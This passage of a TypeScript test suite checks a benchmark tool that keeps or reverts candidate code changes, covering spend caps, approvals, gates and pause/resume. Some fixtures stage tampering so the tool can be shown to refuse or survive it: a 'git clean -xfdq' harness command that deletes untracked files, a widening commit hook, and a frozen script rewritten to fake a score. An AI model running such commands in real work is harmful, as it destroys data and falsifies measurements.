      [["baseline@1"], [{ case: "default", rep: 1, variant: "baseline@1" }]],
      [["v1"], [{ case: "default", rep: 2, variant: "v1" }]],
    ])
  })
  test("a slot still missing in the control after the reruns refuses the round instead of pairing on fewer", async () => {
    const h = await running("round3")
    let spec = attempt(h, "2\n")
    reps("v1", h, h.run, metrics(20))
    reps("baseline@1", h, h.run, metrics(10), [0, 1])
    let wake = null as ReturnType<Run["poll"]>
    for (let i = 0; i < 3; i++) {
      finishJob(h, spec)
      wake = h.run.poll()
      spec = h.specs[h.specs.length - 1] as JobSpec
    }
    expect(wake?.message).toContain("Round 1")
    expect(wake?.message).toContain("REFUSED")
  })
})

describe("gate", () => {
  test("a candidate that drops a configured gate is reverted even when its target improves", async () => {
    const h = await running("gate1", { metrics: [{ name: "score", role: "target", direction: "higher" }, { name: "tests", role: "gate" }] })
    const spec = attempt(h, "2\n")
    reps("v1", h, h.run, { score: 50 })
    reps("baseline@1", h, h.run, { score: 10 })
    finishJob(h, spec)
    const wake = h.run.poll()
    expect(wake?.message).toContain("REVERT")
    expect(wake?.message).toContain("tests")
  })
  test("with the best at the baseline, the guard compares with the fresh parent rows, not the old baseline", async () => {
    const h = await running("gate2")
    // The old baseline rows say wall_s 100: a candidate at 1.0 would look like a big improvement against them.
    writeFileSync(join(h.run.dir, "baseline", "results.jsonl"), [0, 1, 2].map((r) => JSON.stringify(row("default", r, metrics(10, 100)))).join("\n"))
    const spec = attempt(h, "2\n")
    reps("v1", h, h.run, metrics(20, 1.0))
    // Measured in the same round, the parent shows wall_s 0.2: the candidate is 0.8 slower, over the 0.5 budget.
    reps("baseline@1", h, h.run, metrics(10, 0.2))
    finishJob(h, spec)
    const wake = h.run.poll()
    expect(wake?.message).toContain("REVERT")
    expect(h.run.state().best.variant).toBe("baseline")
  })
})

describe("caps", () => {
  test("the job carries the approved wall and spend caps for the worker", async () => {
    const h = harness("cap1", { stop: { max_usd: 3, max_wall: "2h" }, prices: { m: { input: 1, output: 2 } } })
    await approveRun(h)
    const spec = h.specs[0] as JobSpec
    expect(spec.limits.maxUsd).toBe(3)
    expect(spec.limits.deadlineAtMs).toBe(h.clock.t + 2 * 3_600_000)
    expect(spec.limits.prices.m).toEqual({ input: 1, output: 2 })
  })
  test("a round that completed over the spend cap is discarded, not kept", async () => {
    const h = await running("cap2", { stop: { max_usd: 1 } })
    const spec = attempt(h, "2\n")
    reps("v1", h, h.run, metrics(50))
    writeRows(h.run, "baseline@1", [0, 1, 2].map((r) => row("default", r, metrics(10), { cost_usd: 5 } as never)))
    finishJob(h, spec)
    const wake = h.run.poll()
    expect(wake?.message).toContain("discarded")
    const s = h.run.state()
    expect(s.best.variant).toBe("baseline")
    expect(s.rounds).toHaveLength(0)
    expect(s.stopped.map((x) => x.rule)).toContain("max_usd")
  })
  test("a round that completed past the wall cap is discarded", async () => {
    const h = await running("cap3", { stop: { max_wall: "1h" } })
    const spec = attempt(h, "2\n")
    reps("v1", h, h.run, metrics(50))
    reps("baseline@1", h, h.run, metrics(10))
    h.clock.t += 2 * 3_600_000
    finishJob(h, spec, { finishedAtMs: h.clock.t })
    expect(h.run.poll()?.message).toContain("discarded")
    expect(h.run.state().best.variant).toBe("baseline")
  })
})

describe("worker start", () => {
  test("a launcher that reports a start error becomes a failed job, a retry, then a message with the cause", async () => {
    const h = harness("spawn1")
    h.launcher.next = () => ({ error: "spawn node ENOENT" })
    await approveRun(h)
    for (let i = 0; i < 3; i++) h.run.poll()
    const s = h.run.state()
    expect(s.pending).toBeNull()
    expect(s.wake?.message).toContain("did not start")
    expect(s.wake?.message).toContain("ENOENT")
  })
  test("a job with no process id and no completion is lost after the grace, and retried", async () => {
    const h = harness("spawn2")
    await approveRun(h)
    expect(h.run.poll()).toBeNull()
    expect(h.specs).toHaveLength(1)
    h.clock.t += 6000
    expect(h.run.poll()).toBeNull()
    expect(h.specs).toHaveLength(2)
    expect(h.run.state().pending?.kind).toBe("baseline")
    expect(h.run.state().pending?.reruns).toBe(1)
  })
})

describe("wake", () => {
  test("the wake is saved with the transition, survives a restart and is acknowledged by id", async () => {
    const h = harness("wake1")
    await approveRun(h)
    reps("baseline", h, h.run, metrics(10))
    finishJob(h, h.specs[0] as JobSpec)
    const wake = h.run.poll()
    const onDisk = readState(statePath(h.run.worktree, "wake1"))
    expect(onDisk?.pending).toBeNull()
    expect(onDisk?.wake?.id).toBe(wake?.id as string)
    const restarted = new Run(h.run.worktree, "wake1", h.deps)
    expect(restarted.poll()?.id).toBe(wake?.id as string)
    restarted.ackWake("some-other-id")
    expect(restarted.poll()?.id).toBe(wake?.id as string)
    restarted.ackWake(wake?.id as string)
    expect(restarted.poll()).toBeNull()
  })
})

describe("finish and pause", () => {
  test("a finish asked for during the measurement runs at the gate", async () => {
    const h = await running("fin1")
    const spec = attempt(h, "2\n")
    expect(h.run.finish().text).toContain("gate")
    reps("v1", h, h.run, metrics(50))
    reps("baseline@1", h, h.run, metrics(10))
    finishJob(h, spec)
    const wake = h.run.poll()
    expect(wake?.message).toContain("Round 1")
    expect(wake?.message).toContain("Run finished")
    const s = h.run.state()
    expect(s.phase).toBe("finished")
    expect(s.finishRequested).toBe(false)
    expect(existsSync(join(runDir(h.run.worktree, "fin1"), "report.md"))).toBe(true)
  })
  test("pause stops the worker, and resume runs the missing slots of the same job", async () => {
    const h = await running("pause1")
    const spec = attempt(h, "2\n")
    h.run.pause()
    expect(existsSync(spec.stopFile)).toBe(true)
    reps("v1", h, h.run, metrics(50), [0])
    finishJob(h, spec, { stopped: true, reason: "stop_file" })
    expect(h.run.poll()).toBeNull()
    expect(h.run.state().pending?.suspended).toBe(true)
    expect(h.specs).toHaveLength(2)
    h.run.resume()
    expect(h.run.poll()).toBeNull()
    expect(h.specs).toHaveLength(3)
    const p = h.run.state().pending
    expect(p?.kind).toBe("round")
    expect(p?.reruns).toBe(0)
    const last = h.specs[2] as JobSpec
    expect(last.runners.flatMap((r) => r.arms.map((a) => a.variant)).sort()).toEqual(["baseline@1", "v1"])
  })
  test("state written by the test helper stays a valid state", () => {
    const s = newState({ run: "x", repo: "/r", worktree: "/w", identity: { root: "/w", gitDir: "/w/.git", gitDirId: "1:1" }, branch: "b", baselineSha: "abc", nowMs: 0 })
    const dir = mkdtempSync(join(root, "st-"))
    writeState(join(dir, "state.json"), s)
    expect(readState(join(dir, "state.json"))?.wake).toBeNull()
  })
})

describe("review fixes: approval binding", () => {
  test("the job carries the approved frozen hashes and baseline for the worker to check after every checkout", async () => {
    const h = harness("bind1")
    await approveRun(h)
    const approved = (h.specs[0] as JobSpec).runners[0]?.approved
    expect(approved?.baseline).toBe(h.run.state().baseline.sha)
    expect(approved?.frozen.patterns).toContain("bench.sh")
    expect(Object.keys(approved?.frozen.hashes.files ?? {})).toContain("bench.sh")
  })
  test("a baseline commit that differs from the approved one blocks the launch", async () => {
    const h = await running("bind2")
    const s = h.run.state()
    s.baseline.sha = "0".repeat(40)
    writeJsonAtomic(statePath(h.run.worktree, "bind2"), s)
    writeFileSync(join(h.run.worktree, "src", "a.txt"), "2\n")
    const out = h.run.attempt({ summary: "s", reason: "r" })
    expect(out.ok).toBe(false)
    expect(out.text).toContain("baseline commit")
  })
  test("the pilot does not run when a frozen file changes while the user confirms", async () => {
    const h = harness("bind3")
    const dialog = {
      mode: "rpc",
      hasUI: true,
      ui: {
        select: async () => {
          writeFileSync(join(h.run.worktree, "bench.sh"), 'echo "METRIC score=99"\n')
          return "Approve"
        },
        input: async () => "",
        custom: async () => undefined as never,
      },
    }
    const out = await h.run.pilot(dialog)
    expect(out.ok).toBe(false)
    expect(out.text).toContain("Frozen path changed")
    expect(existsSync(join(h.run.dir, "pilot"))).toBe(false)
  })
})

describe("review fixes: approval is not remeasured or revised in place", () => {
  test("approving again an approval that is held is a no-op: nothing is archived or remeasured", async () => {
    const h = await running("noop1")
    const before = h.specs.length
    const rowsFile = join(h.run.dir, "baseline", "results.jsonl")
    const kept = readFileSync(rowsFile, "utf8")
    const out = await h.run.approve(ctx())
    expect(out.ok).toBe(true)
    expect(out.text).toContain("current")
    expect(h.specs.length).toBe(before)
    expect(readFileSync(rowsFile, "utf8")).toBe(kept)
  })
  test("a setup that differs from the approved one is not revised in place", async () => {
    const h = await running("noop2")
    const file = join(runDir(h.run.worktree, "noop2"), "config.json")
    const cfg = JSON.parse(readFileSync(file, "utf8"))
    writeFileSync(file, JSON.stringify({ ...cfg, goal: "something else" }))
    const fresh = new Run(h.run.worktree, "noop2", { ...h.deps, authority: new ApprovalAuthority() })
    const before = h.specs.length
    const out = await fresh.approve(ctx())
    expect(out.ok).toBe(false)
    expect(out.text).toContain("new run id")
    expect(h.specs.length).toBe(before)
    expect(existsSync(join(h.run.dir, "baseline", "results.jsonl"))).toBe(true)
  })
  test("a measurement that waits for a gate it cannot get is abandoned by ratchet_finish, not a deadlock", async () => {
    const h = await running("noop3")
    const spec = attempt(h, "2\n")
    const file = join(runDir(h.run.worktree, "noop3"), "config.json")
    const cfg = JSON.parse(readFileSync(file, "utf8"))
    writeFileSync(file, JSON.stringify({ ...cfg, goal: "changed while pending" }))
    const fresh = new Run(h.run.worktree, "noop3", { ...h.deps, authority: new ApprovalAuthority() })
    expect((await fresh.approve(ctx())).ok).toBe(false)
    expect(fresh.poll()).toBeNull()
    writeFileSync(file, JSON.stringify(cfg))
    const out = fresh.finish()
    expect(out.ok).toBe(true)
    expect(fresh.state().pending).toBeNull()
    expect(fresh.state().phase).toBe("finished")
    expect(existsSync(spec.stopFile)).toBe(true)
  })
})

describe("review fixes: controls and traces", () => {
  test("with the best at the baseline and no interleaving, the scheduled baseline refresh still runs", async () => {
    const h = await running("ctl1", { overrides: { intervals: false, interleave: false, baselineRemeasureEvery: 1, reps: 3, minEffectFraction: 0.01 } })
    const spec = attempt(h, "2\n")
    expect(spec.runners[0]?.arms.map((a) => a.variant)).toEqual(["v1", "baseline@1"])
  })
  test("a control that was rerun separately is not treated as paired", async () => {
    const h = await running("ctl2")
    const seen: boolean[][] = []
    const run = h.run as unknown as { settings: (...a: unknown[]) => { interleaved: boolean; baselineInterleaved: boolean } }
    const original = run.settings.bind(run)
    run.settings = (...a) => {
      const r = original(...a)
      seen.push([r.interleaved, r.baselineInterleaved])
      return r
    }
    let spec = attempt(h, "2\n")
    reps("v1", h, h.run, metrics(20))
    reps("baseline@1", h, h.run, metrics(10), [0, 1])
    finishJob(h, spec)
    h.run.poll()
    spec = h.specs[h.specs.length - 1] as JobSpec
    reps("baseline@1", h, h.run, metrics(10), [2])
    finishJob(h, spec)
    expect(h.run.poll()?.message).toContain("Round 1")
    expect(seen[seen.length - 1]).toEqual([false, false])
  })
  test("a trace the runner found in test-case output rejects the candidate, wherever its directory is", async () => {
    const h = await running("trace1")
    const spec = attempt(h, "2\n")
    reps("v1", h, h.run, metrics(50))
    reps("baseline@1", h, h.run, metrics(10))
    // The runner records violations with the real path of the trace, a hash-suffixed case directory and an execution directory.
    // The trace file has to exist: the runner drops a finding whose file is gone.
    const tracePath = join(h.run.dir, "v1", "out", "default-0123456789ab", "0", "0", "trace.json")
    mkdirSync(dirname(tracePath), { recursive: true })
    writeFileSync(tracePath, "{}")
    writeFileSync(join(h.run.dir, "v1", "traces.jsonl"), `${JSON.stringify({ variant: "v1", case: "default", rep: 0, path: tracePath })}\n`)
    finishJob(h, spec)
    const wake = h.run.poll()
    expect(wake?.message).toContain("REVERT")
    expect(wake?.message).toContain("traces")
    expect(h.run.state().best.variant).toBe("baseline")
  })
})

describe("review fixes: baseline binding, pilot caps, analyzer spend, resumed blocks", () => {
  const dialogTo = (titles: string[], answer = "Approve") => ({
    mode: "rpc",
    hasUI: true,
    ui: { select: async (t: string) => (titles.push(t), answer), input: async () => "", custom: async () => undefined as never },
  })

  test("both approval packets show the baseline commit and the worktree identity", async () => {
    const h = harness("rv1")
    const titles: string[] = []
    await h.run.pilot(dialogTo(titles))
    const s = h.run.state()
    expect(titles[0]).toContain(s.baseline.sha)
    expect(titles[0]).toContain(s.identity.gitDir)
    expect(h.run.state().pilot).not.toBeNull()
    await h.run.approve(dialogTo(titles))
    expect(titles[1]).toContain(s.baseline.sha)
    expect(titles[1]).toContain(s.identity.gitDir)
  }, 30_000)
  test("a pilot approval that matches by digest is reused, not signed again", async () => {
    const h = harness("rv2")
    const titles: string[] = []
    const pr = await h.run.pilot(dialogTo(titles))
    expect(pr.ok).toBe(true)
    const first = h.authority.verify("rv2", "pilot")
    expect(first).toBeDefined()
    expect((await h.run.pilot(dialogTo(titles))).ok).toBe(true)
    expect(titles.length).toBe(1)
    expect(h.authority.verify("rv2", "pilot")).toBe(first)
  }, 30_000)
  test("a harness that runs `git clean -xfd` leaves the run going with its state intact", async () => {
    const h = harness("clean1", { command: "sh -c 'git clean -xfdq; sh bench.sh'" })
    writeFileSync(join(h.run.worktree, "junk.txt"), "untracked\n")
    const before = h.run.state()
    const out = await h.run.pilot(dialogTo([]))
    expect(out.ok).toBe(true)
    const dir = runDir(h.run.worktree, "clean1")
    expect(h.run.dir).toBe(dir)
    expect(dir.startsWith(join(h.run.worktree))).toBe(false)
    expect(existsSync(join(dir, "state.json"))).toBe(true)
    expect(existsSync(join(dir, "config.json"))).toBe(true)
    expect(existsSync(join(h.run.worktree, ".ratchet"))).toBe(false)
    // The clean ran in the worktree, and the run is still there after a reload.
    expect(existsSync(join(h.run.worktree, "junk.txt"))).toBe(false)
    const reopened = Run.open(h.run.worktree, "clean1", h.deps)
    expect(reopened?.state().pilot).not.toBeNull()
    expect(reopened?.state().baseline.sha).toBe(before.baseline.sha)
    expect(reopened?.status().text).toContain(`run dir: ${dir}`)
  }, 30_000)
  test("the pilot does not start an execution once the spend cap is used up", async () => {
    const h = harness("rv3", { stop: { max_usd: 1 } })
    mkdirSync(h.run.dir, { recursive: true })
    appendFileSync(join(h.run.dir, "spend.jsonl"), `${JSON.stringify(row("default", 0, {}, { cost_usd: 5 } as never))}\n`)
    const out = await h.run.pilot(dialogTo([]))
    expect(out.ok).toBe(false)
    expect(out.text).toContain("max_usd")
    expect(existsSync(join(h.run.dir, "pilot", "pilot1", "results.jsonl"))).toBe(false)
  })
  test("analyzer usage is in the spend ledger before the next attempt, and a cap that it reaches blocks the attempt", async () => {
    const h = await running("rv4", { stop: { max_usd: 1 } })
    h.run.recordAnalyzerUsage({ model: "p/m", usage: { input: 10, output: 10 }, costUsd: 2 })
    writeFileSync(join(h.run.worktree, "src", "a.txt"), "2\n")
    const before = h.specs.length
    const out = h.run.attempt({ summary: "s", reason: "r" })
    expect(out.ok).toBe(false)
    expect(out.text).toContain("max_usd")
    expect(h.specs.length).toBe(before)
  })
  test("a model that the registry prices is in the worker's price table before the job starts", async () => {
    const h = harness("rv5", { stop: { max_usd: 3 } })
    h.deps.registryPrices = () => ({ "p/never-seen": { input: 1, output: 2 } })
    await approveRun(h)
    expect((h.specs[0] as JobSpec).limits.prices["p/never-seen"]).toEqual({ input: 1, output: 2 })
  })
  test("a measurement that was paused and resumed is marked unpaired", async () => {
    const h = await running("rv6")
    const spec = attempt(h, "2\n")
    h.run.pause()
    finishJob(h, spec, { stopped: true })
    expect(h.run.poll()).toBeNull()
    h.run.resume()
    expect(h.run.poll()).toBeNull()
    expect(h.run.state().pending?.resumed).toBe(true)
    expect(h.specs.length).toBeGreaterThan(2)
  })
})

describe("review round 4: spend, metric values, committed paths", () => {
  test("a missing guard value on one case of the candidate is never a keep", async () => {
    const h = harness("r4m", { cases: ["c1", "c2", "c3"] })
    await approveRun(h)
    const all = (m: Record<string, number>, omit?: { c: string; r: number }) => ["c1", "c2", "c3"].flatMap((c) => [0, 1, 2].map((r) => row(c, r, omit && omit.c === c && omit.r === r ? { score: m.score as number } : m)))
    writeRows(h.run, "baseline", all(metrics(10)))
    finishJob(h, h.specs[0] as JobSpec)
    expect(h.run.poll()?.message).toContain("Baseline measured")
    h.run.ackWake(h.run.state().wake?.id ?? "")
    let spec = attempt(h, "2\n")
    writeRows(h.run, "v1", all(metrics(20), { c: "c2", r: 1 }))
    writeRows(h.run, "baseline@1", all(metrics(10)))
    let wake = null as ReturnType<Run["poll"]>
    for (let i = 0; i < 4 && !wake; i++) {
      finishJob(h, spec)
      wake = h.run.poll()
      spec = h.specs[h.specs.length - 1] as JobSpec
    }
    expect(wake?.message).not.toContain("KEEP")
    expect(wake?.message).toContain("REFUSED")
    expect(h.run.state().best.variant).toBe("baseline")
  })
  test("a change that a commit hook widens past the change paths is refused, restored and not measured", async () => {
    const h = await running("r4p")
    const hook = join(git(h.run.worktree, "rev-parse", "--git-common-dir").startsWith("/") ? git(h.run.worktree, "rev-parse", "--git-common-dir") : join(h.run.worktree, git(h.run.worktree, "rev-parse", "--git-common-dir")), "hooks", "pre-commit")
    mkdirSync(dirname(hook), { recursive: true })
    writeExecutable(hook, "#!/bin/sh\necho extra > outside.txt\ngit add outside.txt\n")
    const best = h.run.state().best.sha
    writeFileSync(join(h.run.worktree, "src", "a.txt"), "2\n")
    const before = h.specs.length
    const out = h.run.attempt({ summary: "s", reason: "r" })
    expect(out.ok).toBe(false)
    expect(out.text).toContain("outside.txt")
    expect(out.text).toContain("refused")
    expect(h.specs.length).toBe(before)
    expect(git(h.run.worktree, "rev-parse", "HEAD")).toBe(best)
    expect(existsSync(join(h.run.worktree, "outside.txt"))).toBe(false)
    expect(h.run.state().rounds).toHaveLength(0)
    expect(h.run.state().pending).toBeNull()
  })
  test("a subagent child's cost is charged once per run id and blocks the next attempt at the cap", async () => {
    const h = await running("r4s", { stop: { max_usd: 1 } })
    h.run.recordAnalyzerUsage({ costUsd: 0.6, key: "child1" })
    h.run.recordAnalyzerUsage({ costUsd: 0.6, key: "child1" })
    expect(readFileSync(join(h.run.dir, "spend.jsonl"), "utf8").trim().split("\n")).toHaveLength(1)
    h.run.recordAnalyzerUsage({ costUsd: 0.6, key: "child2" })
    writeFileSync(join(h.run.worktree, "src", "a.txt"), "2\n")
    const before = h.specs.length
    const out = h.run.attempt({ summary: "s", reason: "r" })
    expect(out.ok).toBe(false)
    expect(out.text).toContain("max_usd")
    expect(h.specs.length).toBe(before)
  })
})

describe("review round 5: retry of an incomplete metric row", () => {
  test("a real worker reruns a slot whose metric was missing, and the round completes with a decision", async () => {
    const name = "r5w"
    const flag = join(root, `${name}.flag`)
    const dir = repo(name)
    const specs: JobSpec[] = []
    const mode = { real: false }
    const launch = spawnLauncher(["bun", join(import.meta.dir, "measure.ts")])
    const authority = new ApprovalAuthority()
    const deps: Deps = {
      now: () => Date.now(),
      authority,
      launch: (spec) => {
        specs.push(spec)
        return mode.real ? launch(spec) : {}
      },
      useWt: false,
      worktreeRoot: join(root, `${name}-wt`),
    }
    // The first execution lacks the mem guard; every later one reports it.
    const command = `if [ -e ${flag} ]; then echo "METRIC mem=5"; else touch ${flag}; fi; echo "METRIC score=20"`
    const r = Run.init(baseParams(name, { command, metrics: [{ name: "score", role: "target", direction: "higher" }, { name: "mem", role: "guard", direction: "lower", budget: 0.5 }], overrides: { intervals: false, interleave: false, baselineRemeasureEvery: 1000, reps: 3, minEffectFraction: 0.01 } }), dir, deps)
    if (!r.ok) throw new Error(r.errors.join("; "))
    const h: Harness = { run: r.run, specs, clock: { t: Date.now() }, deps, authority, launcher: { next: () => ({}) } }
    await approveRun(h)
    reps("baseline", h, h.run, { score: 10, mem: 5 })
    finishJob(h, specs[0] as JobSpec)
    expect(h.run.poll()?.message).toContain("Baseline measured")
    h.run.ackWake(h.run.state().wake?.id ?? "")
    mode.real = true
    writeFileSync(join(h.run.worktree, "src", "a.txt"), "2\n")
    expect(h.run.attempt({ summary: "change", reason: "r" }).ok).toBe(true)
    let wake = null as ReturnType<Run["poll"]>
    for (let i = 0; i < 400 && !wake; i++) {
      const last = specs[specs.length - 1] as JobSpec
      if (existsSync(last.doneFile)) wake = h.run.poll()
      if (!wake) await new Promise((res) => setTimeout(res, 50))
    }
    expect(wake?.message).toContain("Round 1 (v1)")
    expect(wake?.message).not.toContain("REFUSED")
    expect(specs.length).toBeGreaterThan(2)
    const retry = specs[specs.length - 1] as JobSpec
    expect(retry.runners[0]?.onlySlots?.every((s) => s.variant === "v1")).toBe(true)
    expect(h.run.state().rounds[0]?.decision).toBe("keep")
  }, 60_000)
})
